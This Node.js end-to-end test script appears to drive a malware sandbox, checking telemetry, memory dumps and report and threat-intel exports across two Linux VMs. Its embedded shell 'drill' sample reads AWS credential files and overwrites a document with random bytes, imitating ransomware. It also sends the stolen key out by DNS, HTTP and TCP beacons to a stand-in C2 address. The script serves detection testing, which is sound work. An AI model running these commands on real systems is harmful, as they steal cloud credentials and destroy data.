#!/usr/bin/env node
/**
 * Wave 39 End-to-End Live QEMU Multi-Behavior Drill & Full Report/Export Verification
 * Exercises BOTH linux_alpine and linux_ubuntu live VMs, real /proc/<pid>/mem dumps,
 * ThreatVault archival, ReportView UI + Synthesized Rules modal, and every export endpoint.
 */

const fs = require('fs');
const path = require('path');
const { execSync } = require('child_process');
const { chromium } = require('playwright');

const BASE_URL = process.env.OPENWARE_BASE_URL || 'http://127.0.0.1:8039';
const ARTIFACTS_DIR =
  process.env.ARTIFACTS_DIR ||
  '/home/kripy/.gemini/antigravity/brain/a6d8314a-1089-4aa7-b0e4-f75802fcf705';

function buildDrillScript() {
  return `#!/bin/sh
mkdir -p /tmp/.svc_cache
cat << 'EOF' > /tmp/.svc_cache/dropper.sh
#!/bin/sh
echo "STAGE2_MARKER_W39"
sleep 25
EOF
chmod 0755 /tmp/.svc_cache/dropper.sh

# 1. Multi-level child process tree + long-lived child for real /proc/<pid>/mem read
/tmp/.svc_cache/dropper.sh &
CHILD_PID=$!

# 2. Honey-Vault breach: read /root/.aws/credentials (or /home/ubuntu/.aws/credentials)
CRED_FILE="/root/.aws/credentials"
[ -f "$CRED_FILE" ] || CRED_FILE="/home/ubuntu/.aws/credentials"
AWS_KEY=$(cat "$CRED_FILE" 2>/dev/null | grep -m1 aws_access_key_id | cut -d= -f2 | tr -d ' \\r\\n')
[ -n "$AWS_KEY" ] || AWS_KEY="AKIAIOSFODNN7CANARY"

# 3. Ransomware Canary trip: write high-entropy .locked copy + overwrite canary
DOC_FILE="/root/Documents/financials.xlsx"
[ -f "$DOC_FILE" ] || DOC_FILE="/home/ubuntu/Documents/financials.xlsx"
python3 -c '
import os, sys
p = sys.argv[1]
open(p + ".locked", "wb").write(os.urandom(8192))
open(p, "wb").write(os.urandom(4096))
' "$DOC_FILE" 2>/dev/null || cp "$DOC_FILE" "\${DOC_FILE}.locked"

# 4. Outbound DNS + HTTP + raw TCP C2 beacons (transparently routed to host sinks)
python3 -c '
import socket, struct, sys, urllib.request
key = sys.argv[1]
# Raw UDP DNS query packet for c2-gate.wave39.internal -> 198.51.100.88:53 (DNAT to 192.168.100.2:53)
try:
    q = bytearray(b"\\x12\\x34\\x01\\x00\\x00\\x01\\x00\\x00\\x00\\x00\\x00\\x00")
    for part in "c2-gate.wave39.internal".split("."):
        q.append(len(part))
        q.extend(part.encode())
    q.extend(b"\\x00\\x00\\x01\\x00\\x01")
    us = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    us.settimeout(1.5)
    us.sendto(bytes(q), ("198.51.100.88", 53))
    try: us.recvfrom(512)
    except Exception: pass
    us.close()
except Exception:
    pass

try:
    urllib.request.urlopen("http://198.51.100.88:8080/gate.php?k=" + key, timeout=4).read()
except Exception:
    pass

try:
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    s.settimeout(3)
    s.connect(("198.51.100.88", 4444))
    s.sendall(b"BEACON_W39|" + key.encode() + b"\\n")
    s.close()
except Exception:
    pass
' "$AWS_KEY"

wait $CHILD_PID
`;
}

async function sleep(ms) {
  return new Promise((r) => setTimeout(r, ms));
}

async function detonateSample(osProfile, scriptText) {
  const form = new FormData();
  const blob = new Blob([scriptText], { type: 'text/x-shellscript' });
  form.append('file', blob, 'wave39_multibehavior_drill.sh');
  form.append('os_profile', osProfile);
  form.append('timeout_sec', '180');
  const res = await fetch(`${BASE_URL}/api/v1/sessions/detonate`, {
    method: 'POST',
    body: form,
  });
  if (!res.ok) {
    throw new Error(`detonate (${osProfile}) failed: ${res.status} ${await res.text()}`);
  }
  return await res.json();
}

async function pollLiveTelemetry(sessionId, timeoutMs = 95000) {
  const start = Date.now();
  while (Date.now() - start < timeoutMs) {
    const [sessRes, evRes, hvRes, sinksRes, treeRes, secRes] = await Promise.all([
      fetch(`${BASE_URL}/api/v1/sessions/${sessionId}`),
      fetch(`${BASE_URL}/api/v1/sessions/${sessionId}/events/history`),
      fetch(`${BASE_URL}/api/v1/sessions/${sessionId}/honey_vault`),
      fetch(`${BASE_URL}/api/v1/sessions/${sessionId}/network_sinks`),
      fetch(`${BASE_URL}/api/v1/sessions/${sessionId}/process-tree`),
      fetch(`${BASE_URL}/api/v1/sessions/${sessionId}/secondary_payloads`),
    ]);
    const sess = sessRes.ok ? await sessRes.json() : {};
    const evData = evRes.ok ? await evRes.json() : {};
    const hv = hvRes.ok ? await hvRes.json() : {};
    const sinksData = sinksRes.ok ? await sinksRes.json() : {};
    const treeData = treeRes.ok ? await treeRes.json() : {};
    const secData = secRes.ok ? await secRes.json() : {};

    const events = Array.isArray(evData) ? evData : (evData.events || []);
    const sinks = Array.isArray(sinksData) ? sinksData : (sinksData.network_sinks || sinksData.sinks || []);
    const payloads = Array.isArray(secData) ? secData : (secData.secondary_payloads || secData.payloads || []);
    const hasRansom = events.some(
      (e) =>
        e.action === 'ransomware_canary_tripped' ||
        (Array.isArray(e.tags) && (e.tags.includes('ransomware') || e.tags.includes('data_encrypted')))
    );
    const hasHttpOrTcpSink = sinks.some(
      (s) => String(s.request || '').includes('gate.php') || String(s.request || '').includes('BEACON_W39') || String(s.request || '').includes('4444')
    );
    const hasDropped =
      payloads.some((a) => String(a.path || a.name || '').includes('dropper.sh')) ||
      events.some((e) => String(e.target?.path || '').includes('dropper.sh') && e.category === 'file');

    if (hv.breached && hasRansom && hasHttpOrTcpSink && hasDropped) {
      return { sess, events, hv, sinks, payloads, treeData };
    }
    await sleep(1500);
  }
  const [sessRes, evRes, hvRes, sinksRes, treeRes] = await Promise.all([
    fetch(`${BASE_URL}/api/v1/sessions/${sessionId}`),
    fetch(`${BASE_URL}/api/v1/sessions/${sessionId}/events/history`),
    fetch(`${BASE_URL}/api/v1/sessions/${sessionId}/honey_vault`),
    fetch(`${BASE_URL}/api/v1/sessions/${sessionId}/network_sinks`),
    fetch(`${BASE_URL}/api/v1/sessions/${sessionId}/process-tree`),
  ]);
  const evJson = await evRes.json();
  const sinksJson = await sinksRes.json();
  return {
    sess: await sessRes.json(),
    events: Array.isArray(evJson) ? evJson : (evJson.events || []),
    hv: await hvRes.json(),
    sinks: Array.isArray(sinksJson) ? sinksJson : (sinksJson.network_sinks || []),
    treeData: await treeRes.json(),
    timedOut: true,
  };
}

function findDumpablePid(events, treeData) {
  const candidates = [];
  const walk = (nodes) => {
    for (const n of nodes || []) {
      const cmd = String(n.cmdline || '');
      const exe = String(n.exe || '');
      if (n.pid > 50 && (cmd.includes('sleep') || cmd.includes('dropper.sh') || exe.includes('python3'))) {
        candidates.push({ pid: n.pid, prio: cmd.includes('sleep') ? 3 : cmd.includes('dropper.sh') ? 2 : 1 });
      }
      walk(n.children);
    }
  };
  walk(Array.isArray(treeData) ? treeData : (treeData.tree || []));
  for (const e of events) {
    const pid = e.actor?.pid || 0;
    const cmd = String(e.actor?.cmdline || '');
    if (pid > 50 && (cmd.includes('sleep 25') || cmd.includes('dropper.sh'))) {
      candidates.push({ pid, prio: cmd.includes('sleep') ? 4 : 3 });
    }
  }
  candidates.sort((a, b) => b.prio - a.prio || b.pid - a.pid);
  const seen = new Set();
  return candidates.filter((c) => !seen.has(c.pid) && seen.add(c.pid)).map((c) => c.pid);
}

async function verifyOnDemandMemoryDump(sessionId, candidatePids) {
  for (const pid of candidatePids) {
    const mapRes = await fetch(`${BASE_URL}/api/v1/sessions/${sessionId}/processes/${pid}/memory_map`);
    if (!mapRes.ok) continue;
    const mapJson = await mapRes.json();
    const segs = mapJson.segments || [];
    const readable = segs.find(
      (s) =>
        String(s.perms || '').includes('r') &&
        !String(s.pathname || '').includes('[vvar]') &&
        !String(s.pathname || '').includes('[vsyscall]')
    );
    if (!readable) continue;

    const dumpRes = await fetch(`${BASE_URL}/api/v1/sessions/${sessionId}/processes/${pid}/dump`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ start_addr: readable.start, size_bytes: 1024 }),
    });
    if (!dumpRes.ok) continue;
    const dumpJson = await dumpRes.json();
    if (dumpJson.is_synthetic === false && dumpJson.source === 'guest_proc_mem' && dumpJson.size_bytes > 0) {
      return { pid, segment: readable, dump: dumpJson, segmentCount: segs.length };
    }
  }
  return null;
}

async function verifyAllExports(sessionId, osProfile) {
  const rep1 = await fetch(`${BASE_URL}/api/v1/sessions/${sessionId}/report`);
  if (!rep1.ok) throw new Error(`/report failed: ${rep1.status}`);
  const rep1Json = await rep1.json();

  const repJsonRes = await fetch(`${BASE_URL}/api/v1/sessions/${sessionId}/report.json`);
  if (!repJsonRes.ok) throw new Error(`/report.json failed: ${repJsonRes.status}`);
  const repJson = await repJsonRes.json();

  const pdfRes = await fetch(`${BASE_URL}/api/v1/sessions/${sessionId}/report.pdf`);
  if (!pdfRes.ok) throw new Error(`/report.pdf failed: ${pdfRes.status}`);
  const pdfBuf = Buffer.from(await pdfRes.arrayBuffer());
  if (!pdfBuf.slice(0, 5).toString('ascii').startsWith('%PDF-') || pdfBuf.byteLength <= 5000) {
    throw new Error(`Invalid PDF: len=${pdfBuf.byteLength}, header=${pdfBuf.slice(0, 8).toString('ascii')}`);
  }

  const stixRes = await fetch(`${BASE_URL}/api/v1/sessions/${sessionId}/export/stix`);
  if (!stixRes.ok) throw new Error(`/export/stix failed: ${stixRes.status}`);
  const stix = await stixRes.json();
  if (stix.type !== 'bundle' || !Array.isArray(stix.objects) || stix.objects.length < 3) {
    throw new Error(`Invalid STIX bundle: objects=${stix.objects?.length}`);
  }

  const mispRes = await fetch(`${BASE_URL}/api/v1/sessions/${sessionId}/export/misp`);
  if (!mispRes.ok) throw new Error(`/export/misp failed: ${mispRes.status}`);
  const misp = await mispRes.json();
  if (!misp.Event || !Array.isArray(misp.Event.Attribute) || misp.Event.Attribute.length < 3) {
    throw new Error(`Invalid MISP event: attrs=${misp.Event?.Attribute?.length}`);
  }

  const openiocRes = await fetch(`${BASE_URL}/api/v1/sessions/${sessionId}/export/openioc`);
  if (!openiocRes.ok) throw new Error(`/export/openioc failed: ${openiocRes.status}`);
  const openiocXml = await openiocRes.text();
  if (!openiocXml.includes('<ioc') || !openiocXml.includes('IndicatorItem')) {
    throw new Error('Invalid OpenIOC XML');
  }

  const bundleRes = await fetch(`${BASE_URL}/api/v1/sessions/${sessionId}/export/bundle`);
  if (!bundleRes.ok) throw new Error(`/export/bundle failed: ${bundleRes.status}`);
  const bundleBuf = Buffer.from(await bundleRes.arrayBuffer());
  const tmpBundle = `/tmp/wave39_verify_${osProfile}.openware`;
  fs.writeFileSync(tmpBundle, bundleBuf);
  const pyCheckBundle = execSync(
    `PYTHONPATH=backend .venv/bin/python -c "import json,sys; from app.reporting.case_bundle import verify_case_bundle; ok,m,errs = verify_case_bundle('${tmpBundle}'); print(json.dumps({'ok':ok,'files':len(m.get('files',{})),'errs':errs})); sys.exit(0 if ok else 1)"`,
    { encoding: 'utf8' }
  );
  fs.unlinkSync(tmpBundle);

  const zipRes = await fetch(`${BASE_URL}/api/v1/sessions/${sessionId}/export/artifacts.zip`);
  if (!zipRes.ok) throw new Error(`/export/artifacts.zip failed: ${zipRes.status}`);
  const zipBuf = Buffer.from(await zipRes.arrayBuffer());
  const tmpZip = `/tmp/wave39_verify_${osProfile}.zip`;
  fs.writeFileSync(tmpZip, zipBuf);
  const pyCheckZip = execSync(
    `.venv/bin/python -c "import json,zipfile,sys; zf=zipfile.ZipFile('${tmpZip}'); names=zf.namelist(); m=json.loads(zf.read('artifacts_manifest.json')); print(json.dumps({'count':len(names),'manifest_total':m['total_artifacts'],'names':names})); sys.exit(0 if ('artifacts_manifest.json' in names and m['total_artifacts']>=1) else 1)"`,
    { encoding: 'utf8' }
  );
  fs.unlinkSync(tmpZip);

  const pcapRes = await fetch(`${BASE_URL}/api/v1/sessions/${sessionId}/pcap`);
  if (!pcapRes.ok) throw new Error(`/pcap failed: ${pcapRes.status}`);
  const pcapBuf = Buffer.from(await pcapRes.arrayBuffer());
  const pcapMagic = pcapBuf.readUInt32LE(0);
  if (pcapBuf.byteLength < 24 || ![0xa1b2c3d4, 0xd4c3b2a1, 0x0a0d0d0a].includes(pcapMagic)) {
    throw new Error(`Invalid PCAP: len=${pcapBuf.byteLength}, magic=0x${pcapMagic.toString(16)}`);
  }

  const rulesRes = await fetch(`${BASE_URL}/api/v1/sessions/${sessionId}/rules/synthesized`);
  if (!rulesRes.ok) throw new Error(`/rules/synthesized failed: ${rulesRes.status}`);
  const rulesJson = await rulesRes.json();

  return {
    reportScore: rep1Json.verdict?.score,
    jsonSample: repJson.sample?.name,
    pdfBytes: pdfBuf.byteLength,
    stixObjects: stix.objects.length,
    mispAttributes: misp.Event.Attribute.length,
    openiocLen: openiocXml.length,
    bundleInfo: JSON.parse(pyCheckBundle.trim()),
    zipInfo: JSON.parse(pyCheckZip.trim()),
    pcapBytes: pcapBuf.byteLength,
    rules: rulesJson.rules || [],
  };
}

async function runProfileDrill(browser, osProfile, expectedOsLabel) {
  console.log(`\n=== [${osProfile}] Starting Multi-Behavior Drill ===`);
  const scriptText = buildDrillScript();
  const det = await detonateSample(osProfile, scriptText);
  const sessionId = det.session_id;
  console.log(`[${osProfile}] Session launched: ${sessionId}`);

  const live = await pollLiveTelemetry(sessionId);
  if (live.timedOut) {
    throw new Error(
      `[${osProfile}] Timed out waiting for multi-behavior telemetry: hv=${JSON.stringify(live.hv)}, sinks=${(live.sinks || []).length}, events=${live.events.length}`
    );
  }
  console.log(
    `[${osProfile}] Live telemetry ready: hv_breaches=${live.hv.breach_count}, sinks=${(live.sinks || []).length}, payloads=${(live.payloads || []).length}, events=${live.events.length}`
  );

  // Verify real on-demand guest /proc/<pid>/mem dump BEFORE terminating VM
  const candidatePids = findDumpablePid(live.events, live.treeData);
  const memDumpResult = await verifyOnDemandMemoryDump(sessionId, candidatePids);
  if (!memDumpResult) {
    throw new Error(`[${osProfile}] Failed to obtain non-synthetic guest /proc/<pid>/mem dump (candidates=${JSON.stringify(candidatePids)})`);
  }
  console.log(
    `[${osProfile}] Real guest /proc/${memDumpResult.pid}/mem dump verified at ${memDumpResult.segment.start}: ${memDumpResult.dump.size_bytes} bytes (${memDumpResult.dump.source}, segs=${memDumpResult.segmentCount})`
  );

  // Capture live Cockpit screenshot with Honey-Vault + telemetry on Alpine
  if (osProfile === 'linux_alpine') {
    const cPage = await browser.newPage({ viewport: { width: 1520, height: 920 } });
    await cPage.goto(`${BASE_URL}/sandbox?session=${sessionId}`, { waitUntil: 'networkidle' });
    await cPage.waitForSelector('#honey-vault-alert', { timeout: 15000 });
    await cPage.screenshot({ path: path.join(ARTIFACTS_DIR, 'wave39_cockpit_multibehavior_alerts.png') });
    await cPage.close();
  }

  // Terminate & archive session cleanly into ThreatVault
  const stopRes = await fetch(`${BASE_URL}/api/v1/sessions/${sessionId}/terminate`, { method: 'POST' });
  if (!stopRes.ok) throw new Error(`terminate (${sessionId}) failed: ${stopRes.status}`);
  await sleep(1500);
  console.log(`[${osProfile}] Session ${sessionId} stopped & archived to ThreatVault.`);

  // Verify ALL forensic export endpoints on stopped/archived session
  const exports = await verifyAllExports(sessionId, osProfile);
  console.log(`[${osProfile}] Exports verified:`, JSON.stringify({
    reportScore: exports.reportScore,
    pdfBytes: exports.pdfBytes,
    stixObjects: exports.stixObjects,
    mispAttributes: exports.mispAttributes,
    bundleInfo: exports.bundleInfo,
    zipInfo: exports.zipInfo,
    pcapBytes: exports.pcapBytes,
    ruleTypes: exports.rules.map((r) => r.rule_type),
  }));

  // Verify live archived /report?session=... in Chromium
  const page = await browser.newPage({ viewport: { width: 1480, height: 980 } });
  const consoleErrors = [];
  const failedRequests = [];
  page.on('console', (msg) => {
    if (msg.type() === 'error') consoleErrors.push(msg.text());
  });
  page.on('pageerror', (err) => consoleErrors.push(String(err)));
  page.on('response', (resp) => {
    if (resp.status() >= 400 && !resp.url().includes('favicon')) {
      failedRequests.push(`${resp.status()} ${resp.url()}`);
    }
  });

  await page.goto(`${BASE_URL}/report?session=${sessionId}`, { waitUntil: 'networkidle' });
  await page.waitForSelector('#report-honey-vault-alert', { timeout: 15000 });
  await page.waitForSelector('#report-ransomware-alert', { timeout: 15000 });

  const uiText = await page.locator('.report-executive-dossier').innerText();
  if (!uiText.includes('wave39_multibehavior_drill.sh')) {
    throw new Error(`[${osProfile}] ReportView missing real sample name`);
  }
  if (!uiText.includes(expectedOsLabel)) {
    throw new Error(`[${osProfile}] ReportView missing OS label "${expectedOsLabel}"`);
  }
  if (!uiText.includes('100') || !uiText.includes('MALICIOUS')) {
    throw new Error(`[${osProfile}] ReportView missing 100 / MALICIOUS verdict`);
  }
  if (!uiText.includes('198.51.100.88')) {
    throw new Error(`[${osProfile}] ReportView missing C2 IP 198.51.100.88`);
  }
  if (!uiText.includes('dropper.sh')) {
    throw new Error(`[${osProfile}] ReportView missing dropped artifact dropper.sh`);
  }

  await page.screenshot({
    path: path.join(ARTIFACTS_DIR, `wave39_${osProfile}_report_dossier.png`),
    fullPage: false,
  });

  // Open Synthesized Rules modal and assert Sigma/YARA/Suricata contain real telemetry
  await page.getByRole('button', { name: /Synthesized Rules/i }).click();
  await page.waitForSelector('text=AUTOMATED DETECTION RULE SYNTHESIZER', { timeout: 10000 });
  await page.waitForSelector('pre', { timeout: 10000 });
  const sigmaText = (await page.locator('pre').allInnerTexts()).join('\n');
  await page.getByRole('button', { name: /YARA Rules/i }).click();
  await sleep(300);
  const yaraText = (await page.locator('pre').allInnerTexts()).join('\n');
  await page.getByRole('button', { name: /Suricata IDS/i }).click();
  await sleep(300);
  const suricataText = (await page.locator('pre').allInnerTexts()).join('\n');

  if (yaraText.includes('198.51.100.23:4444') || suricataText.includes('198.51.100.23')) {
    throw new Error(`[${osProfile}] Synthesized Rules still showing hardcoded 198.51.100.23 fallback!`);
  }
  if (!suricataText.includes('198.51.100.88')) {
    throw new Error(`[${osProfile}] Suricata modal missing real C2 IP 198.51.100.88: ${suricataText}`);
  }
  if (osProfile === 'linux_ubuntu') {
    await page.screenshot({
      path: path.join(ARTIFACTS_DIR, 'wave39_synthesized_rules_modal.png'),
    });
  }

  await page.close();

  if (consoleErrors.length > 0 || failedRequests.length > 0) {
    throw new Error(
      `[${osProfile}] Browser errors detected: console=${JSON.stringify(consoleErrors)}, http=${JSON.stringify(failedRequests)}`
    );
  }

  return {
    osProfile,
    sessionId,
    hvBreaches: live.hv.breach_count,
    memDump: {
      pid: memDumpResult.pid,
      startAddr: memDumpResult.segment.start,
      sizeBytes: memDumpResult.dump.size_bytes,
      source: memDumpResult.dump.source,
    },
    exports: {
      pdfBytes: exports.pdfBytes,
      stixObjects: exports.stixObjects,
      mispAttributes: exports.mispAttributes,
      bundleFiles: exports.bundleInfo.files,
      zipArtifacts: exports.zipInfo.manifest_total,
      pcapBytes: exports.pcapBytes,
      sigmaPreview: sigmaText.split('\n')[0],
      yaraPreview: yaraText.split('\n')[0],
      suricataPreview: suricataText.split('\n')[0],
    },
  };
}

async function main() {
  const browser = await chromium.launch({
    executablePath: process.env.PLAYWRIGHT_CHROMIUM_EXECUTABLE_PATH || '/usr/bin/chromium',
    headless: true,
    args: ['--no-sandbox', '--disable-dev-shm-usage'],
  });
  try {
    const alpineRes = await runProfileDrill(browser, 'linux_alpine', 'Alpine Linux 3.19');
    const ubuntuRes = await runProfileDrill(browser, 'linux_ubuntu', 'Ubuntu 24.04 LTS');
    console.log('\n=== WAVE 39 LIVE E2E SUMMARY ===');
    console.log(JSON.stringify({ alpineRes, ubuntuRes }, null, 2));
  } finally {
    await browser.close();
  }
}

main().catch((err) => {
  console.error('WAVE 39 VERIFICATION FAILED:', err);
  process.exit(1);
});
